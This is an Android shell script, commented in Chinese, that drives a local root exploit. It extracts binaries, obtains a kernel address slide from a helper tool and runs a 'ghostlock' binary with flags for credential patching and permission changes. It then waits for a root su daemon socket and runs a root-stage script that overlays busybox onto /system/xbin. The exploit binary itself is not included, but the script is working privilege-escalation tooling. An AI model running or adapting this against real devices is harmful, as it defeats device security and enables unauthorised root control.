#!/system/bin/sh
# run.sh — root-debug 一键脚本（设备侧）
#   adb push root-debug /data/local/tmp/
#   adb shell sh /data/local/tmp/root-debug/run.sh
# 步骤：提取 → chmod → 取 slide → ghostlock（root → exec su -d）→ 等 @rootd
#        → su -c 'sh rootstage.sh'（busybox overlay 挂 /system/xbin）
set -u
DIR=${RD_DIR:-/data/local/tmp/root-debug}
cd "$DIR" || { echo "no $DIR"; exit 1; }

# 1) 提取（如果有 tar 包）
if [ -f root-debug.tar ]; then
    tar -xf root-debug.tar -C "$DIR" 2>/dev/null || ./busybox tar -xf root-debug.tar -C "$DIR"
fi
chmod 755 ghostlock su busybox 2>/dev/null

# 2) slide
SLIDE=${SLIDE:-}
if [ -z "$SLIDE" ] && [ -x /data/local/tmp/pslide3 ]; then
    SLIDE=$(/data/local/tmp/pslide3 2>/dev/null | sed -n 's/.*best=0x\([0-9a-fA-F]*\).*/0x\1/p' | head -1)
fi
if [ -z "$SLIDE" ]; then echo "!! no slide (pslide3 missing?)"; exit 1; fi
echo "slide=$SLIDE"

# 3) ghostlock → root → exec su -d
rm -f "$DIR/sel.log"
( KS_LIVE=1 KS_PARK=1 KS_RPT=1 KS_NOMO=1 KS_SLIDE=$SLIDE KS_CREDSTAMP=1 KS_CRED=1 \
  KS_COMM=ghostloc KS_MISC1=1 KS_FIN_MIN=1 KS_PERM=1 KS_SUD=1 KS_SU=$DIR/sudaemon \
  "$DIR/ghostlock" 0xFFFFFFE000000000 0xFFFFFFF000000000 >"$DIR/sel.log" 2>&1 ) &

# 4) 等 @rootd
up=0
for i in $(seq 1 180); do
    if grep -q "@rootd" /proc/net/unix 2>/dev/null; then up=1; break; fi
    sleep 1
done
if [ "$up" != 1 ]; then echo "!! @rootd not up (see $DIR/sel.log)"; exit 1; fi
echo "su daemon up"

# 5) root stage（通过 su）
"$DIR/sudaemon" -c "sh $DIR/rootstage.sh"
